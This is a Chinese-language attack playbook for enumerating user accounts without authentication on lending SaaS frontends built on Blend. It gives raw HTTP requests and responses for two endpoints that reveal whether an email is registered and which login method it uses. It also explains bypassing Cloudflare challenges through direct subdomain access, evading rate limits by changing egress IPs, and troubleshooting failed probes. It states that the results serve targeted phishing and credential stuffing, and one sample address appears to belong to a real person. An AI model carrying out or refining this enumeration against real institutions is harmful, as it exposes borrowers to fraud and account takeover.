# Blend 借贷 SaaS —— GET /api/public/user-settings 未认证账号枚举

## 0. 前置条件
- 目标为 Blend 系借贷 SaaS 前端。入口主机常见形态：`applymortgage.<brand>.com`、`app.applymortgage.<brand>.com`。
- 主站（www）可能被 Cloudflare 挑战，但上述子域直连**不走挑战**，可直接访问。
- 无需账号 / 无需 Cookie / 无需 XSRF-TOKEN。
- 准备两个邮箱：一个确定存在的、一个随机不存在（如 `zz-nonexist-<随机数>@example-mail-check.net`）作为基线。

## 1. 阴性基线（必须先做）
随机不存在邮箱 → 期望 404 纯文本 `User not found`。这一步排除「统一返回 200」的假象。

```
GET /api/public/user-settings?email=zz-nonexist-1793819875%40example-mail-check.net HTTP/1.1
Host: applymortgage.<brand>.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*

---
HTTP/1.1 404
Content-Type: text/plain; charset=utf-8
Content-Length: 14

User not found
```

## 2. 阳性判定（存在性 oracle + 登录方式指纹）
已注册邮箱 → 200 JSON，body 只有 `loginMethod`。

```
GET /api/public/user-settings?email=<EXISTING_EMAIL>%40<domain> HTTP/1.1
Host: applymortgage.<brand>.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*

---
HTTP/1.1 200
Content-Type: application/json; charset=utf-8
Content-Length: 21

{"loginMethod":"SSO"}
```

`loginMethod` 实测取值：
- `SSO` —— 走企业/机构 SSO 的账号
- `anonymousBorrower` —— 匿名借款人（合成会话账号，形如 `<uuid>@interim.sso.blend.com`）

说明这是**全用户类型统一的账号目录查询**，不只覆盖 SSO。

## 3. 第二主机 / 大小写 / 归一化行为
- `https://app.applymortgage.<brand>.com/api/public/user-settings?email=...` → 同一差异响应，缺陷同源存在于多个前端主机。
- 大写变体（如 `SOVERTON@SOFI.ORG`）→ 仍 200，**大小写不敏感**。
- plus-tag 变体（`name+probe@domain`）→ 404，**不做 plus-tag 归一化**，枚举时别用 tag 变形探。
- 15 次请求内、间隔 2-3s 未出现 429 / 挑战。

## 4. 同族分支：POST /api/public/borrowers
注册/申请接口的存在性错误分支同样可当 oracle。此路径需要首页下发的 `XSRF-TOKEN`。

```
POST /api/public/borrowers HTTP/1.1
Host: applymortgage.<brand>.com
Content-Type: application/json
X-CSRF-Token: <首页下发的 XSRF-TOKEN>
X-Requested-With: XMLHttpRequest

{"username":"<EXISTING_EMAIL>","password":"<REDACTED>","loanType":"MORTGAGE"}

---
HTTP/1.1 400
Content-Type: text/plain; charset=utf-8
Content-Length: 38

A user with this email already exists.
```
响应体不含姓名/手机号，仅存在性。

## 5. 边界确认（别在这上面浪费预算）
下列尝试均失败，说明该接口**不泄露 PII**，只是存在性 oracle：
- 扩展参数被严格白名单拦：`?full=true`、`?include=profile,phone` → 400
  ```json
  {"status":400,"statusText":"Bad Request","errors":[{"field":"full","location":"query","messages":["\"full\" is not allowed"],"types":["object.allowUnknown"]}]}
  ```
- 以 email 为键的其它数据路由（匿名会话下）全部 404：`/api/users?email=`、`/api/borrowers?email=`、`/api/public/borrowers?email=`、`/api/public/short-form-borrowers?email=`。

## 6. 失败/误判的常见原因
| 现象 | 原因 |
|---|---|
| 返回 HTML / 403 / `cf-mitigated` | 打到了带 Cloudflare 挑战的主机，换 applymortgage 类子域直连 |
| 所有邮箱都 200 | 没做阴性基线；或该主机是另一套前端，body 不是 `{"loginMethod":...}` |
| 所有邮箱都 404 | 邮箱被 URL 编码坏了（`@` 必须编码为 `%40`），或该 brand 不在此 Blend 实例内 |
| 400 `"... is not allowed"` | 加了多余 query 参数，接口是 allowUnknown=false 的严格 schema |
| 429 / 验证码 | 触发频控，降速或换出口；本接口 15 次内通常无频控 |

## 7. 影响面
可批量判定任意邮箱是否为该机构借款人/申请人账号，并按 `SSO` / `anonymousBorrower` 分桶 → 为针对性钓鱼、撞库、OTP/短信面攻击提供精确靶单筛选。不产出会话、不产出 PII。